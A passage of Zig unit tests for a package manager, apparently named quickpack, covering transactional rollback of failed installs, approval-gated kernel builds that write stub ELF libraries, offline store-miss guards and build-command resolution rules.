    const orig_cwd_z = try alloc.dupeSentinel(u8, orig_cwd, 0);
    defer alloc.free(orig_cwd_z);

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root_rel = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root_rel);
    const proj_dir = try std.fmt.allocPrint(alloc, "{s}/{s}", .{ orig_cwd, root_rel });
    defer alloc.free(proj_dir);
    const proj_dir_z = try alloc.dupeSentinel(u8, proj_dir, 0);
    defer alloc.free(proj_dir_z);

    try tmp.dir.createDirPath(io, "pkg");
    try tmp.dir.createDirPath(io, "kern");
    try tmp.dir.createDirPath(io, "qpk_home");
    try tmp.dir.writeFile(io, .{ .sub_path = "pkg/LICENSE", .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "pkg/data.txt", .data = "version-1\n" });

    // 1. Mid-way failure (bad patch on reinstall) preserves v1 install intact and leaves zero .staging residue.
    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(proj_dir_z.ptr));
    defer _ = std.c.chdir(orig_cwd_z.ptr);

    const cwd = std.Io.Dir.cwd();
    const linux_triple = manifest.TargetTriple{ .backend = "cuda", .os = "linux", .arch = "x86_64" };
    const qpk_home = try std.fmt.allocPrint(alloc, "{s}/qpk_home", .{proj_dir});
    defer alloc.free(qpk_home);

    var m_v1 = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: staged-53
        \\  version: 0.1.0
        \\libs:
        \\  demo:
        \\    source: path
        \\    path: ./pkg
        \\
    );
    defer m_v1.deinit();
    var e1 = try fetcher.installDepWithOptions(alloc, io, m_v1.findDepConst("demo").?, "cuda", .{
        .target_triple = linux_triple,
        .store_root = ".store53",
        .run_builds = false,
        .home_env = .{ .quickpack_home = qpk_home },
    });
    defer e1.deinit(alloc);
    {
        const got = try cwd.readFileAlloc(io, ".store53/libs/demo/data.txt", alloc, .limited(1024));
        defer alloc.free(got);
        try std.testing.expectEqualStrings("version-1\n", got);
    }

    // Mutate source to v2 and attach a broken patch -> reinstall MUST fail and keep v1 bit-for-bit!
    try tmp.dir.writeFile(io, .{ .sub_path = "pkg/data.txt", .data = "version-2\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "bad.patch", .data = "--- a/data.txt\n+++ b/data.txt\n@@ -1 +1 @@\n-nonexistent-line\n+patched\n" });
    var m_bad = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: staged-53
        \\  version: 0.1.0
        \\libs:
        \\  demo:
        \\    source: path
        \\    path: ./pkg
        \\    patches:
        \\      - bad.patch
        \\
    );
    defer m_bad.deinit();
    try std.testing.expectError(
        fetcher.FetchError.PatchFailed,
        fetcher.installDepWithOptions(alloc, io, m_bad.findDepConst("demo").?, "cuda", .{
            .target_triple = linux_triple,
            .store_root = ".store53",
            .run_builds = false,
            .home_env = .{ .quickpack_home = qpk_home },
        }),
    );
    {
        const got = try cwd.readFileAlloc(io, ".store53/libs/demo/data.txt", alloc, .limited(1024));
        defer alloc.free(got);
        try std.testing.expectEqualStrings("version-1\n", got);
    }
    try std.testing.expectError(error.FileNotFound, cwd.statFile(io, ".store53/.staging", .{}));

    // Clean v2 reinstall swaps new tree in atomically and leaves zero .staging residue.
    var e2 = try fetcher.installDepWithOptions(alloc, io, m_v1.findDepConst("demo").?, "cuda", .{
        .target_triple = linux_triple,
        .store_root = ".store53",
        .run_builds = false,
        .home_env = .{ .quickpack_home = qpk_home },
    });
    defer e2.deinit(alloc);
    {
        const got = try cwd.readFileAlloc(io, ".store53/libs/demo/data.txt", alloc, .limited(1024));
        defer alloc.free(got);
        try std.testing.expectEqualStrings("version-2\n", got);
    }
    try std.testing.expectError(error.FileNotFound, cwd.statFile(io, ".store53/.staging", .{}));

    // 2. Read-only `<store>/kernels` fails commit preserving v1 tree and leaving `plugins/` untouched.
    const elf_v1_cmd = "(printf '\\177ELF\\002\\001\\000\\000\\000\\000\\000\\000\\000\\000\\000\\000\\003\\000' && dd if=/dev/zero bs=46 count=1 2>/dev/null && printf 'V1') > libk53.so";
    const elf_v2_cmd = "(printf '\\177ELF\\002\\001\\000\\000\\000\\000\\000\\000\\000\\000\\000\\000\\003\\000' && dd if=/dev/zero bs=46 count=1 2>/dev/null && printf 'V2') > libk53.so";
    try tmp.dir.writeFile(io, .{ .sub_path = "kern/LICENSE", .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n" });
    const k_yaml_v1 = try std.fmt.allocPrint(alloc,
        \\package:
        \\  name: k53
        \\  version: 0.1.0
        \\  kind: kernel
        \\  license: MIT
        \\entrypoints:
        \\  cuda:
        \\    library: libk53{{ext}}
        \\    symbol: k53_init
        \\    build: {s}
        \\
    , .{elf_v1_cmd});
    defer alloc.free(k_yaml_v1);
    try tmp.dir.writeFile(io, .{ .sub_path = "kern/quickpack.yaml", .data = k_yaml_v1 });

    var m_k = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: staged-53-k
        \\  version: 0.1.0
        \\kernels:
        \\  k53:
        \\    source: path
        \\    path: ./kern
        \\
    );
    defer m_k.deinit();
    const k_dep = m_k.findDepConst("k53").?;

    // Approve & install v1.
    var req1: approval.Request = .{ .name = "k53" };
    var k_pre1 = try fetcher.installDepWithOptions(alloc, io, k_dep, "cuda", .{
        .target_triple = linux_triple,
        .store_root = ".store53k",
        .run_builds = false,
        .request = &req1,
        .enforce_approval = true,
        .home_env = .{ .quickpack_home = qpk_home },
    });
    defer k_pre1.deinit(alloc);
    try approval.check(alloc, io, .{ .quickpack_home = qpk_home }, req1.digest.?, true);
    var k_v1 = try fetcher.installDepWithOptions(alloc, io, k_dep, "cuda", .{
        .target_triple = linux_triple,
        .store_root = ".store53k",
        .run_builds = true,
        .enforce_approval = true,
        .home_env = .{ .quickpack_home = qpk_home },
    });
    defer k_v1.deinit(alloc);
    try std.testing.expectError(error.FileNotFound, cwd.statFile(io, ".store53k/plugins/libk53.so", .{}));

    // Prepare approved v2 source.
    const k_yaml_v2 = try std.fmt.allocPrint(alloc,
        \\package:
        \\  name: k53
        \\  version: 0.2.0
        \\  kind: kernel
        \\  license: MIT
        \\entrypoints:
        \\  cuda:
        \\    library: libk53{{ext}}
        \\    symbol: k53_init
        \\    build: {s}
        \\
    , .{elf_v2_cmd});
    defer alloc.free(k_yaml_v2);
    try tmp.dir.writeFile(io, .{ .sub_path = "kern/quickpack.yaml", .data = k_yaml_v2 });
    var req2: approval.Request = .{ .name = "k53" };
    var k_pre2 = try fetcher.installDepWithOptions(alloc, io, k_dep, "cuda", .{
        .target_triple = linux_triple,
        .store_root = ".store53k_req",
        .run_builds = false,
        .request = &req2,
        .enforce_approval = true,
        .home_env = .{ .quickpack_home = qpk_home },
    });
    defer k_pre2.deinit(alloc);
    try approval.check(alloc, io, .{ .quickpack_home = qpk_home }, req2.digest.?, true);

    if (std.c.geteuid() != 0) {
        try std.testing.expectEqual(@as(c_int, 0), std.c.chmod(".store53k/kernels", 0o555));
        defer _ = std.c.chmod(".store53k/kernels", 0o755);
        try std.testing.expectError(
            fetcher.FetchError.IoFailed,
            fetcher.installDepWithOptions(alloc, io, k_dep, "cuda", .{
                .target_triple = linux_triple,
                .store_root = ".store53k",
                .run_builds = true,
                .enforce_approval = true,
                .home_env = .{ .quickpack_home = qpk_home },
            }),
        );
        try std.testing.expectEqual(@as(c_int, 0), std.c.chmod(".store53k/kernels", 0o755));
        const inst = try cwd.readFileAlloc(io, ".store53k/kernels/k53/libk53.so", alloc, .limited(1024));
        defer alloc.free(inst);
        try std.testing.expect(std.mem.endsWith(u8, inst, "V1"));
        try std.testing.expectError(error.FileNotFound, cwd.statFile(io, ".store53k/plugins/libk53.so", .{}));
    }

    // Clean v2 reinstall updates `kernels/k53` to V2 with zero .staging residue and zero flat copies.
    var k_v2 = try fetcher.installDepWithOptions(alloc, io, k_dep, "cuda", .{
        .target_triple = linux_triple,
        .store_root = ".store53k",
        .run_builds = true,
        .enforce_approval = true,
        .home_env = .{ .quickpack_home = qpk_home },
    });
    defer k_v2.deinit(alloc);
    {
        const inst = try cwd.readFileAlloc(io, ".store53k/kernels/k53/libk53.so", alloc, .limited(1024));
        defer alloc.free(inst);
        try std.testing.expect(std.mem.endsWith(u8, inst, "V2"));
    }
    try std.testing.expectError(error.FileNotFound, cwd.statFile(io, ".store53k/plugins/libk53.so", .{}));
    try std.testing.expectError(error.FileNotFound, cwd.statFile(io, ".store53k/.staging", .{}));
}

test "#53: multi-lib kernel flat wiring is transactional-only with zero mixed files on failure" {
    const approval = @import("approval.zig");
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    const orig_cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(orig_cwd);
    const orig_cwd_z = try alloc.dupeSentinel(u8, orig_cwd, 0);
    defer alloc.free(orig_cwd_z);

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root_rel = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root_rel);
    const proj_dir = try std.fmt.allocPrint(alloc, "{s}/{s}", .{ orig_cwd, root_rel });
    defer alloc.free(proj_dir);
    const proj_dir_z = try alloc.dupeSentinel(u8, proj_dir, 0);
    defer alloc.free(proj_dir_z);

    try tmp.dir.createDirPath(io, "kern");
    try tmp.dir.createDirPath(io, "qpk_home");
    try tmp.dir.writeFile(io, .{ .sub_path = "kern/LICENSE", .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n" });
    const consumer_yaml =
        \\package:
        \\  name: multi-lib-53
        \\  version: 0.1.0
        \\kernels:
        \\  k53:
        \\    source: path
        \\    path: ./kern
        \\
    ;
    try tmp.dir.writeFile(io, .{ .sub_path = "quickpack.yaml", .data = consumer_yaml });

    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(proj_dir_z.ptr));
    defer _ = std.c.chdir(orig_cwd_z.ptr);

    const cwd = std.Io.Dir.cwd();
    const linux_triple = manifest.TargetTriple{ .backend = "cuda", .os = "linux", .arch = "x86_64" };
    const qpk_home = try std.fmt.allocPrint(alloc, "{s}/qpk_home", .{proj_dir});
    defer alloc.free(qpk_home);

    var m_k = try manifest.Manifest.parseFromYaml(alloc, consumer_yaml);
    defer m_k.deinit();
    const k_dep = m_k.findDepConst("k53").?;
    const lib_names = [_][]const u8{ "a", "b", "c", "d", "e", "z", "k53" };

    // 1. Install V1 transactionally -> tree + all 7 `.so` files in `.quickpack/plugins/` hold V1.
    const v1_yaml =
        \\package:
        \\  name: k53
        \\  version: 0.1.0
        \\  kind: kernel
        \\  license: MIT
        \\entrypoints:
        \\  cuda:
        \\    library: libk53{ext}
        \\    symbol: k53_init
        \\    build: (printf '\177ELF\002\001\000\000\000\000\000\000\000\000\000\000\003\000' && dd if=/dev/zero bs=46 count=1 2>/dev/null && printf 'V1') > libk53.so && for n in a b c d e z; do printf 'stub-V1' > lib$n.so; done
        \\
    ;
    try tmp.dir.writeFile(io, .{ .sub_path = "kern/quickpack.yaml", .data = v1_yaml });
    {
        var req: approval.Request = .{ .name = "k53" };
        var pre_lf = manifest.Lockfile.init(alloc);
        defer pre_lf.deinit();
        _ = try fetcher.installTransactional(alloc, io, &m_k, &pre_lf, &.{}, "cuda", .{
            .target_triple = linux_triple,
            .run_builds = false,
            .request = &req,
            .enforce_approval = true,
            .home_env = .{ .quickpack_home = qpk_home },
        });
        var lf1 = manifest.Lockfile.init(alloc);
        defer lf1.deinit();
        _ = try fetcher.installTransactional(alloc, io, &m_k, &lf1, &.{}, "cuda", .{
            .target_triple = linux_triple,
            .run_builds = true,
            .enforce_approval = true,
            .home_env = .{ .quickpack_home = qpk_home },
        });
    }
    for (lib_names) |n| {
        const pth = try std.fmt.allocPrint(alloc, ".quickpack/plugins/lib{s}.so", .{n});
        defer alloc.free(pth);
        const w = try cwd.readFileAlloc(io, pth, alloc, .limited(1024));
        defer alloc.free(w);
        try std.testing.expect(std.mem.endsWith(u8, w, "V1"));
    }

    // 2. Prepare V2 with all 7 libraries. Even with `.quickpack/plugins/libz.so` 0444 and
    //    `.quickpack/plugins` 0555, standalone `installDepWithOptions` never writes live
    //    `plugins/`, leaving zero mixed files (all 7 wired files stay V1).
    const v2_yaml =
        \\package:
        \\  name: k53
        \\  version: 0.2.0
        \\  kind: kernel
        \\  license: MIT
        \\entrypoints:
        \\  cuda:
        \\    library: libk53{ext}
        \\    symbol: k53_init
        \\    build: (printf '\177ELF\002\001\000\000\000\000\000\000\000\000\000\000\003\000' && dd if=/dev/zero bs=46 count=1 2>/dev/null && printf 'V2') > libk53.so && for n in a b c d e z; do printf 'stub-V2' > lib$n.so; done
        \\
    ;
    try tmp.dir.writeFile(io, .{ .sub_path = "kern/quickpack.yaml", .data = v2_yaml });
    {
        var req: approval.Request = .{ .name = "k53" };
        var pre = try fetcher.installDepWithOptions(alloc, io, k_dep, "cuda", .{
            .target_triple = linux_triple,
            .store_root = ".store_req_v2",
            .run_builds = false,
            .request = &req,
            .enforce_approval = true,
            .home_env = .{ .quickpack_home = qpk_home },
        });
        defer pre.deinit(alloc);
        try approval.check(alloc, io, .{ .quickpack_home = qpk_home }, req.digest.?, true);
    }
    if (std.c.geteuid() != 0) {
        try std.testing.expectEqual(@as(c_int, 0), std.c.chmod(".quickpack/plugins/libz.so", 0o444));
        defer _ = std.c.chmod(".quickpack/plugins/libz.so", 0o644);
        try std.testing.expectEqual(@as(c_int, 0), std.c.chmod(".quickpack/plugins", 0o555));
        defer _ = std.c.chmod(".quickpack/plugins", 0o755);
        var st_v2 = try fetcher.installDepWithOptions(alloc, io, k_dep, "cuda", .{
            .target_triple = linux_triple,
            .store_root = ".quickpack",
            .run_builds = true,
            .enforce_approval = true,
            .home_env = .{ .quickpack_home = qpk_home },
        });
        defer st_v2.deinit(alloc);
        try std.testing.expectEqual(@as(c_int, 0), std.c.chmod(".quickpack/plugins", 0o755));
        try std.testing.expectEqual(@as(c_int, 0), std.c.chmod(".quickpack/plugins/libz.so", 0o644));
        for (lib_names) |n| {
            const pth = try std.fmt.allocPrint(alloc, ".quickpack/plugins/lib{s}.so", .{n});
            defer alloc.free(pth);
            const w = try cwd.readFileAlloc(io, pth, alloc, .limited(1024));
            defer alloc.free(w);
            try std.testing.expect(std.mem.endsWith(u8, w, "V1"));
        }
    }

    // Restore V1 transactionally before testing a failing transactional V2 upgrade.
    try tmp.dir.writeFile(io, .{ .sub_path = "kern/quickpack.yaml", .data = v1_yaml });
    {
        var lf_restore = manifest.Lockfile.init(alloc);
        defer lf_restore.deinit();
        _ = try fetcher.installTransactional(alloc, io, &m_k, &lf_restore, &.{}, "cuda", .{
            .target_triple = linux_triple,
            .run_builds = true,
            .enforce_approval = true,
            .home_env = .{ .quickpack_home = qpk_home },
        });
    }

    // 3. Failing transactional V2 build (emits partial V2 libs then exits non-zero) discards
    //    private `stage/` and leaves both `kernels/k53` and all 7 `plugins/` files 100% V1.
    const v2_fail_yaml =
        \\package:
        \\  name: k53
        \\  version: 0.2.0
        \\  kind: kernel
        \\  license: MIT
        \\entrypoints:
        \\  cuda:
        \\    library: libk53{ext}
        \\    symbol: k53_init
        \\    build: (printf '\177ELF\002\001\000\000\000\000\000\000\000\000\000\000\003\000' && dd if=/dev/zero bs=46 count=1 2>/dev/null && printf 'V2') > libk53.so && for n in a b c d e; do printf 'stub-V2' > lib$n.so; done && exit 1
        \\
    ;
    try tmp.dir.writeFile(io, .{ .sub_path = "kern/quickpack.yaml", .data = v2_fail_yaml });
    {
        var req: approval.Request = .{ .name = "k53" };
        var pre_lf = manifest.Lockfile.init(alloc);
        defer pre_lf.deinit();
        _ = try fetcher.installTransactional(alloc, io, &m_k, &pre_lf, &.{}, "cuda", .{
            .target_triple = linux_triple,
            .run_builds = false,
            .request = &req,
            .enforce_approval = true,
            .home_env = .{ .quickpack_home = qpk_home },
        });
        var fail_lf = manifest.Lockfile.init(alloc);
        defer fail_lf.deinit();
        try std.testing.expectError(
            fetcher.FetchError.Exited,
            fetcher.installTransactional(alloc, io, &m_k, &fail_lf, &.{}, "cuda", .{
                .target_triple = linux_triple,
                .run_builds = true,
                .enforce_approval = true,
                .home_env = .{ .quickpack_home = qpk_home },
            }),
        );
    }
    {
        const inst = try cwd.readFileAlloc(io, ".quickpack/kernels/k53/liba.so", alloc, .limited(1024));
        defer alloc.free(inst);
        try std.testing.expect(std.mem.endsWith(u8, inst, "V1"));
    }
    for (lib_names) |n| {
        const pth = try std.fmt.allocPrint(alloc, ".quickpack/plugins/lib{s}.so", .{n});
        defer alloc.free(pth);
        const w = try cwd.readFileAlloc(io, pth, alloc, .limited(1024));
        defer alloc.free(w);
        try std.testing.expect(std.mem.endsWith(u8, w, "V1"));
    }

    // 4. Clean transactional V2 install atomically swaps `.quickpack/` so both `kernels/k53`
    //    and all 7 `plugins/` files transition together to V2.
    try tmp.dir.writeFile(io, .{ .sub_path = "kern/quickpack.yaml", .data = v2_yaml });
    {
        var req: approval.Request = .{ .name = "k53" };
        var pre_lf = manifest.Lockfile.init(alloc);
        defer pre_lf.deinit();
        _ = try fetcher.installTransactional(alloc, io, &m_k, &pre_lf, &.{}, "cuda", .{
            .target_triple = linux_triple,
            .run_builds = false,
            .request = &req,
            .enforce_approval = true,
            .home_env = .{ .quickpack_home = qpk_home },
        });
        var lf2 = manifest.Lockfile.init(alloc);
        defer lf2.deinit();
        _ = try fetcher.installTransactional(alloc, io, &m_k, &lf2, &.{}, "cuda", .{
            .target_triple = linux_triple,
            .run_builds = true,
            .enforce_approval = true,
            .home_env = .{ .quickpack_home = qpk_home },
        });
    }
    {
        const inst = try cwd.readFileAlloc(io, ".quickpack/kernels/k53/liba.so", alloc, .limited(1024));
        defer alloc.free(inst);
        try std.testing.expect(std.mem.endsWith(u8, inst, "V2"));
    }
    for (lib_names) |n| {
        const pth = try std.fmt.allocPrint(alloc, ".quickpack/plugins/lib{s}.so", .{n});
        defer alloc.free(pth);
        const w = try cwd.readFileAlloc(io, pth, alloc, .limited(1024));
        defer alloc.free(w);
        try std.testing.expect(std.mem.endsWith(u8, w, "V2"));
    }
}

test "#1398: preflight mixed-section guard and installDepWithOptions offline guard fail closed with StoreMiss" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const resolution = @import("resolution.zig");

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const orig_cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(orig_cwd);
    const orig_cwd_z = try alloc.dupeSentinel(u8, orig_cwd, 0);
    defer alloc.free(orig_cwd_z);

    const proj_dir = try std.fmt.allocPrint(alloc, "{s}/.zig-cache/tmp/{s}", .{ orig_cwd, &tmp.sub_path });
    defer alloc.free(proj_dir);
    const proj_dir_z = try alloc.dupeSentinel(u8, proj_dir, 0);
    defer alloc.free(proj_dir_z);

    try tmp.dir.createDirPath(io, "dep_a");
    try tmp.dir.createDirPath(io, "dep_b");
    try tmp.dir.createDirPath(io, "qpk_home");
    try tmp.dir.writeFile(io, .{ .sub_path = "dep_a/LICENSE", .data = "MIT License\nPermission is hereby granted, free of charge.\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "dep_a/a.txt", .data = "v1-a\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "dep_b/LICENSE", .data = "MIT License\nPermission is hereby granted, free of charge.\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "dep_b/b.txt", .data = "v1-b\n" });
    const mix_yaml =
        \\package:
        \\  name: mix1398
        \\  version: 0.1.0
        \\  license: MIT
        \\libs:
        \\  depa:
        \\    source: path
        \\    path: ./dep_a
        \\  depb:
        \\    source: path
        \\    path: ./dep_b
        \\
    ;
    try tmp.dir.writeFile(io, .{ .sub_path = "quickpack.yaml", .data = mix_yaml });

    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(proj_dir_z.ptr));
    defer _ = std.c.chdir(orig_cwd_z.ptr);

    const qpk_home = try std.fmt.allocPrint(alloc, "{s}/qpk_home", .{proj_dir});
    defer alloc.free(qpk_home);
    const cpu_triple = manifest.TargetTriple{ .backend = "cpu", .os = "linux", .arch = "arm64" };

    var m = try manifest.Manifest.parseFromYaml(alloc, mix_yaml);
    defer m.deinit();

    // Local-only install populates `.quickpack/` with depa & depb while leaving `qpk_home/store/` empty.
    const inputs = try resolution.prepare(&m);
    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    _ = try fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "cpu", .{
        .target_triple = cpu_triple,
        .run_builds = false,
        .use_shared_store = false,
        .inputs_digest = inputs,
        .home_env = .{ .quickpack_home = qpk_home },
    });

    const sec = lf.sectionFor(cpu_triple).?;
    const depa_ent = sec.findEntry("depa").?;
    const depb_ent = sec.findEntry("depb").?;
    const depa_prep = try manifest.validateLockedPin(depa_ent);
    const depb_prep = try manifest.validateLockedPin(depb_ent);

    // 0. Warm `.quickpack/` with an invalid/unwritable `QUICKPACK_HOME`: `preflight` must
    //    return `.warm` without opening the shared store.
    const fp = try resolution.checkFingerprint(&lf, &m, cpu_triple, false, "qpk");
    const warm_replay = try resolution.preflight(
        io,
        &lf,
        sec,
        &m,
        cpu_triple,
        fp.expected,
        true,
        .{ .quickpack_home = "/nonexistent-readonly-home-1398/should-not-open" },
        false,
    );
    try std.testing.expectEqual(resolution.Replay.warm, warm_replay);

    // Publish ONLY `depb` into the per-user shared store, then delete `.quickpack/libs/depb`.
    var gs = try global_store_tests.GlobalStore.open(alloc, .{ .quickpack_home = qpk_home }, .shared);
    defer gs.close();
    {
        var depb_dir = try store_mod.Dir.openPath(alloc, ".quickpack/libs/depb");
        defer depb_dir.close();
        try gs.publishSrc(depb_prep[0..64], depb_dir.fd);
    }
    try std.Io.Dir.cwd().deleteTree(io, ".quickpack/libs/depb");

    // 1. Guard 1 (`resolution.preflight` final offline loop): fails closed with `StoreMiss`
    //    because `depa` is absent from the shared store even though `depb` is present there.
    try std.testing.expectError(
        error.StoreMiss,
        resolution.preflight(io, &lf, sec, &m, cpu_triple, fp.expected, true, .{ .quickpack_home = qpk_home }, false),
    );

    // 2. Guard 2 (`fetcher.installDepWithOptions` offline guard): even when called directly
    //    (bypassing `preflight`) with a real existing `path:` source, missing `store/src`
    //    MUST fail closed with `FetchError.StoreMiss` instead of falling through to local copy.
    const dep_a_spec = m.findDepConst("depa").?;
    try std.testing.expectError(
        fetcher.FetchError.StoreMiss,
        fetcher.installDepWithOptions(alloc, io, dep_a_spec, "cpu", .{
            .target_triple = cpu_triple,
            .store_root = ".quickpack",
            .run_builds = false,
            .offline = true,
            .global_store = &gs,
            .locked_prepared_sha256 = depa_prep[0..64].*,
            .locked_source_sha256 = depa_prep[0..64].*,
        }),
    );
}

test "quickpack (#1274): resolveBuildCommand precedence, argv vs shell, per-OS maps, and build key hashing" {
    const a = std.testing.allocator;
    const approval = @import("approval.zig");
    const cli_args = @import("cli_args.zig");

    // 1. Parse argv arrays + per-OS maps across entrypoints, dep.build, and scripts.build.
    const yaml =
        \\package:
        \\  name: build-v1-demo
        \\  version: 0.1.0
        \\entrypoints:
        \\  metal:
        \\    library: zig-out/lib/libdemo{ext}
        \\    build:
        \\      macos: ["zig", "build", "-Dmetal"]
        \\      default: ["zig", "build", "-Dgeneric"]
        \\  default:
        \\    library: zig-out/lib/libdemo{ext}
        \\    build:
        \\      linux: "make -j4 linux"
        \\      macos: ["make", "macos"]
        \\scripts:
        \\  build:
        \\    macos: ["echo", "script-mac"]
        \\    linux: ["echo", "script-linux"]
        \\  test: zig build test
        \\
    ;
    var m = try manifest.Manifest.parseFromYaml(a, yaml);
    defer m.deinit();

    // Local precedence: entrypoints.<ep>.build beats entrypoints.default.build and scripts.build.
    const mac_metal = manifest.resolveBuildCommand(.{ .mode = .local, .pkg = &m, .endpoint = "metal", .target_os = "macos" }).?;
    try std.testing.expect(mac_metal.eql(.{ .exec = &.{ "zig", "build", "-Dmetal" } }));
    const lin_metal = manifest.resolveBuildCommand(.{ .mode = .local, .pkg = &m, .endpoint = "metal", .target_os = "linux" }).?;
    try std.testing.expect(lin_metal.eql(.{ .exec = &.{ "zig", "build", "-Dgeneric" } }));

    // Fallback from non-matching endpoint to entrypoints.default.build.
    const lin_cpu = manifest.resolveBuildCommand(.{ .mode = .local, .pkg = &m, .endpoint = "cpu", .target_os = "linux" }).?;
    try std.testing.expect(lin_cpu.eql(.{ .shell = "make -j4 linux" }));
    const mac_cpu = manifest.resolveBuildCommand(.{ .mode = .local, .pkg = &m, .endpoint = "cpu", .target_os = "macos" }).?;
    try std.testing.expect(mac_cpu.eql(.{ .exec = &.{ "make", "macos" } }));

    // Package without entrypoints: local falls back to scripts.build, then implicit build.zig;
    // install NEVER executes an implicit build.zig, and scripts.build only for commands that qpk links.
    var with_command = try manifest.Manifest.parseFromYaml(a,
        \\package:
        \\  name: tool
        \\bin:
        \\  tool: out/tool
        \\scripts:
        \\  build: make tool
        \\
    );
    defer with_command.deinit();
    const from_script: manifest.BuildResolveInput = .{ .mode = .install, .pkg = &with_command, .endpoint = "cpu", .target_os = "macos", .links_commands = true };
    try std.testing.expect(manifest.resolveBuildCommand(from_script).?.eql(.{ .shell = "make tool" }));
    var without_links = from_script;
    without_links.links_commands = false;
    try std.testing.expect(manifest.resolveBuildCommand(without_links) == null);
    var of_consumer: manifest.DepSpec = .{ .name = @constCast("tool"), .kind = .lib, .source = .path, .build_cmd = .{ .direct = .{ .shell = @constCast("make mine") } } };
    var with_consumer = from_script;
    with_consumer.dep = &of_consumer;
    try std.testing.expect(manifest.resolveBuildCommand(with_consumer).?.eql(.{ .shell = "make mine" }));
    // `source_only` wants the files of the package as they are. A build of the dependency itself still runs.
    of_consumer.source_only = true;
    try std.testing.expect(manifest.resolveBuildCommand(with_consumer).?.eql(.{ .shell = "make mine" }));
    of_consumer.build_cmd = null;
    try std.testing.expect(manifest.resolveBuildCommand(with_consumer) == null);
    // A package for other endpoints only is not built here.
    var elsewhere = try manifest.Manifest.parseFromYaml(a,
        \\package:
        \\  name: tool
        \\bin:
        \\  tool: out/tool
        \\entrypoints:
        \\  cuda:
        \\    library: out/lib.so
        \\scripts:
        \\  build: make tool
        \\
    );
    defer elsewhere.deinit();
    try std.testing.expect(manifest.resolveBuildCommand(.{ .mode = .install, .pkg = &elsewhere, .endpoint = "cpu", .target_os = "linux", .links_commands = true }) == null);

    var script_only = try manifest.Manifest.parseFromYaml(a,
        \\package:
        \\  name: scripts-only
        \\scripts:
        \\  build: ["zig", "build", "-Dlocal"]
        \\
    );
    defer script_only.deinit();
    try std.testing.expect(manifest.resolveBuildCommand(.{ .mode = .local, .pkg = &script_only, .endpoint = "cpu", .target_os = "macos" }).?.eql(.{ .exec = &.{ "zig", "build", "-Dlocal" } }));
    try std.testing.expect(manifest.resolveBuildCommand(.{ .mode = .install, .pkg = &script_only, .endpoint = "cpu", .target_os = "macos", .has_build_zig = true, .links_commands = true }) == null);

    var empty_m = try manifest.Manifest.initDefault(a, "bare-zig");
    defer empty_m.deinit();
    try std.testing.expect(manifest.resolveBuildCommand(.{ .mode = .local, .pkg = &empty_m, .endpoint = "cpu", .target_os = "linux", .has_build_zig = true }).?.eql(.{ .exec = &.{ "zig", "build" } }));
    try std.testing.expect(manifest.resolveBuildCommand(.{ .mode = .local, .pkg = &empty_m, .endpoint = "cpu", .target_os = "linux", .has_build_zig = false }) == null);

    // 2. Reject unknown OS keys, empty maps, empty argv lists, and empty argv strings.
    for ([_][]const u8{
        "package:\n  name: bad1\nscripts:\n  build: []\n",
        "package:\n  name: bad2\nscripts:\n  build: [\"zig\", \"\"]\n",
        "package:\n  name: bad3\nscripts:\n  build: {}\n",
        "package:\n  name: bad4\nscripts:\n  build:\n    windows: [\"zig\", \"build\"]\n",
    }) |bad_yaml| {
        try std.testing.expectError(error.InvalidManifest, manifest.Manifest.parseFromYaml(a, bad_yaml));
    }

    // 3. YAML serialization round-trip preserves argv arrays and per-OS maps.
    const ser = try m.serialize(a);
    defer a.free(ser);
    var rt = try manifest.Manifest.parseFromYaml(a, ser);
    defer rt.deinit();
    try std.testing.expect(manifest.resolveBuildCommand(.{ .mode = .local, .pkg = &rt, .endpoint = "metal", .target_os = "macos" }).?.eql(.{ .exec = &.{ "zig", "build", "-Dmetal" } }));
    try std.testing.expect(manifest.resolveBuildCommand(.{ .mode = .local, .pkg = &rt, .endpoint = "cpu", .target_os = "linux" }).?.eql(.{ .shell = "make -j4 linux" }));

    // 4. Domain-tagged build key: shell matches legacy digest; argv never collides with shell or differently-split argv.
    const no_ov: ?*const adapter.AdapterOverlay = null;
    const no_patches: []const manifest.LockedPatch = &.{};
    const d_legacy = approval.digest("/usr/bin:/bin", "p", "a b", "s", "p", "i", "cpu", "cpu/linux/x86_64", no_ov, no_patches);
    const d_shell = approval.digestCommand("/usr/bin:/bin", "p", .{ .shell = "a b" }, "s", "p", "i", "cpu", "cpu/linux/x86_64", no_ov, no_patches, &.{});
    const d_argv_1 = approval.digestCommand("/usr/bin:/bin", "p", .{ .exec = &.{"a b"} }, "s", "p", "i", "cpu", "cpu/linux/x86_64", no_ov, no_patches, &.{});
    const d_argv_2 = approval.digestCommand("/usr/bin:/bin", "p", .{ .exec = &.{ "a", "b" } }, "s", "p", "i", "cpu", "cpu/linux/x86_64", no_ov, no_patches, &.{});
    try std.testing.expectEqualSlices(u8, &d_legacy, &d_shell);
    try std.testing.expect(!std.mem.eql(u8, &d_shell, &d_argv_1));
    try std.testing.expect(!std.mem.eql(u8, &d_shell, &d_argv_2));
    try std.testing.expect(!std.mem.eql(u8, &d_argv_1, &d_argv_2));

    // 5. First-class `qpk build` CLI parsing.
